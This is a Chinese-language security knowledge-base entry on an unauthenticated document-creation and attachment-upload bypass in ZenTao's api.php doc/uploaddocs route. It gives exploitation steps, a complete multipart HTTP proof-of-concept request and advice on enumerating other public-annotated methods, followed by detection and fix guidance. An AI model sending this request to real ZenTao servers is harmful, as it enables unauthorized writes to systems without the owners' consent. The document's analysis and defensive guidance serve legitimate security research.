---
id: web-generic-auth-zentao-doc-uploaddocs-access-public-unauth
title: 禅道 doc/uploadDocs 标记 @access public：反射路由绕过登录未授权创建文档/上传附件
type: scenario
domain: web
path: web/generic/auth
technique: zentao-doc-uploaddocs-access-public-unauth
tags:
- php
- zentao
- auth-bypass
- unauth
- api
- router
- file-upload
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1138
  verified_at: '2026-12-13T08:59:04+08:00'
  notes: 已对照原文全文与11张图片核对；access public路由未授权与文档创建截图一致；checkPrivForCreate放行条件原文未解释已按medium保留并弱化绝对表述
url: /docs/web/generic/auth/web-generic-auth-zentao-doc-uploaddocs-access-public-unauth/
draft: false
kb_aliases:
- 禅道 doc uploadDocs 未授权
- ZenTao uploadDocs 未授权
- 禅道 api.php m=doc&f=uploaddocs
- 禅道反射路由未授权
- 禅道未授权建文档
- '@access public 路由'
---

## 一句话结论

禅道 `doc` 控制器的 `uploadDocs` 在 docblock 中标记 `@access public`，框架的 `api.php?m=doc&f=uploaddocs` 反射路由因此允许未登录调用；只需提交包含 `uploadFormat=combinedDocs`、`lib`（存在的文档库 ID）、`type`、`title` 与 `files[]` 的 multipart 表单，即可在不登录的情况下创建文档并走附件上传分支（原文请求仅携带 `zentaosid` 会话 Cookie）。

## 原理

- **反射路由信任注解**：禅道通过 `api.php?m=<模块>&f=<方法>` 反射调用控制器方法；方法 docblock 中的 `@access public` 会让路由层跳过登录校验，而常规方法仍要求会话与权限。`doc/control.php` 的 `uploadDocs($objectType, $objectID, $libID, $moduleID = 0, $docType = '')` 正是 `@access public`。
- **方法内部流程**：`if(!empty($_POST))` 后先 `loadModel('doc')->getLibByID($libID)`（`dao->findByID($libID)->from(TABLE_DOCLIB)->fetch()`）并用 `docZen->checkPrivForCreate($doclib, $objectType)` 做创建权限检查；不通过则返回 accessDenied。
- **表单组装与校验**：通过 `form::data($this->config->doc->form->create)->setDefault('addedBy', $this->app->user->account)->get()` 从 `$_POST` 组装文档数据（`form` 构造时 `rawdata = (object)$_POST`）；`form::config` 对 `textarea`/`richtext` 字段执行 `convertField`，并对 `required` 字段做 notempty 校验。
- **写入**：`$this->post->uploadFormat == 'combinedDocs'` 时调用 `$this->doc->create($docData)`，否则 `createSeparateDocs`。`doc->create` 内 `loadModel('file')->getUpload()` 取 `files[]`，`type == 'attachment'` 时要求存在文件；最后 `dao->insert(TABLE_DOC)` 写入文档记录。
- **为什么未授权成立**：认证被 `@access public` 在路由层豁免，方法内仅有的 `checkPrivForCreate` 在原文复现的数据条件下放行（默认文档库、`objectType=1` 等），原文未解释其放行条件，推测该检查依赖文档库数据/版本而未能阻止匿名写入（以目标版本源码为准）。`getLibByID` 只要求 `doclib` 表中存在对应 ID（原文称“表里默认存在并且知道 id 即可”）。
- **复现结果**：审计/复现版本 v20.1.1；请求成功后后台“文档统计”出现新建文档（标题 `adminadmin`），证明未授权写操作完成。
- **边界**：`checkPrivForCreate` 的具体放行条件以目标版本源码为准；原文只证明文档记录创建与附件字段处理，未证明上传内容可被解析执行。

## 触发条件

- 禅道 v20.1.1（原文审计/复现版本）或存在同样 `@access public` 标注的版本。
- `/api.php` 可达，`doc` 模块可按 `m=doc&f=uploaddocs` 路由。
- `doclib` 表存在可用记录（路由 `libID` 与表单 `lib` 指向存在的库）。
- 没有额外 WAF/反向代理拦截该路由或 multipart 表单。

## 利用步骤

1. 审计 `doc/control.php`，确认 `uploadDocs` 的 `@access public` 标注与内部流程。
2. 搭建实例抓包确认路由与参数顺序：`/api.php?m=doc&f=uploaddocs&objectType=1&objectID=2&libID=3&moduleID=4&docType=5`。
3. 发送 multipart POST，携带 `addedBy`、`module`、`uploadFormat=combinedDocs`、`lib`、`type`、`title`、`acl`、`uid` 与 `files[]` 文件字段。
4. 观察响应成功，并在后台文档列表/统计中确认新文档出现（原文截图显示“创建的文档 1”）。

## PoC

```http
POST /api.php?m=doc&f=uploaddocs&objectType=1&objectID=2&libID=3&moduleID=4&docType=5 HTTP/1.1
Host: TARGET
Content-Type: multipart/form-data; boundary=----BOUNDARY

------BOUNDARY
Content-Disposition: form-data; name="addedBy"

admin
------BOUNDARY
Content-Disposition: form-data; name="uploadFormat"

combinedDocs
------BOUNDARY
Content-Disposition: form-data; name="lib"

1
------BOUNDARY
Content-Disposition: form-data; name="type"

attachment
------BOUNDARY
Content-Disposition: form-data; name="title"

adminadmin
------BOUNDARY
Content-Disposition: form-data; name="acl"

private
------BOUNDARY
Content-Disposition: form-data; name="uid"

111
------BOUNDARY
Content-Disposition: form-data; name="files[]"; filename="1.jpg"
Content-Type: image/jpeg

aaaa
------BOUNDARY--
```

成功判据：响应无 accessDenied，后台文档统计出现对应标题的新文档。

## 变体与关联

- 路由枚举：同一 `api.php?m=<module>&f=<method>` 机制可用于批量排查其它控制器中标注 `@access public` 的方法（上传、导出、删除类方法优先）。
- 分支变体：`uploadFormat` 非 `combinedDocs` 走 `createSeparateDocs`；`type` 取 `html/word/ppt/excel/attachment` 时进入不同字段与文件处理路径。
- 关联：[[web-generic-auth-zentao-qvd-2024-15263-testcase-deny-session-user-bypass]]（同走 `api.php?m=...` 路由的认证绕过）、[[web-generic-sqli-zentao-api-getmodel-sql-select]]（api.php 反射调用另一分支）、[[web-generic-file-upload-zentao-importminiprogram-zip-extract-race]]（禅道另一上传面）。
- 边界：`doclib` 无默认数据或 `checkPrivForCreate` 严格校验时，需要先获得可访问的文档库 ID 或有效会话；文件落盘路径与可访问性未在原文验证。

## 检测与防御

- 修复：`@access public` 只用于确实允许匿名的接口；`uploadDocs` 等写操作必须在方法内重新校验登录与权限，不能依赖路由注解。
- 加固：定期审计控制器 docblock 中的 `@access public`；对 `api.php` 的 `m/f` 路由做方法白名单；升级到修复版本。
- 检测：未带会话 Cookie 的 `POST /api.php?m=doc&f=uploaddocs`；multipart 中出现 `uploadFormat`、`lib`、`files[]` 组合；后台出现来源异常的文档记录。
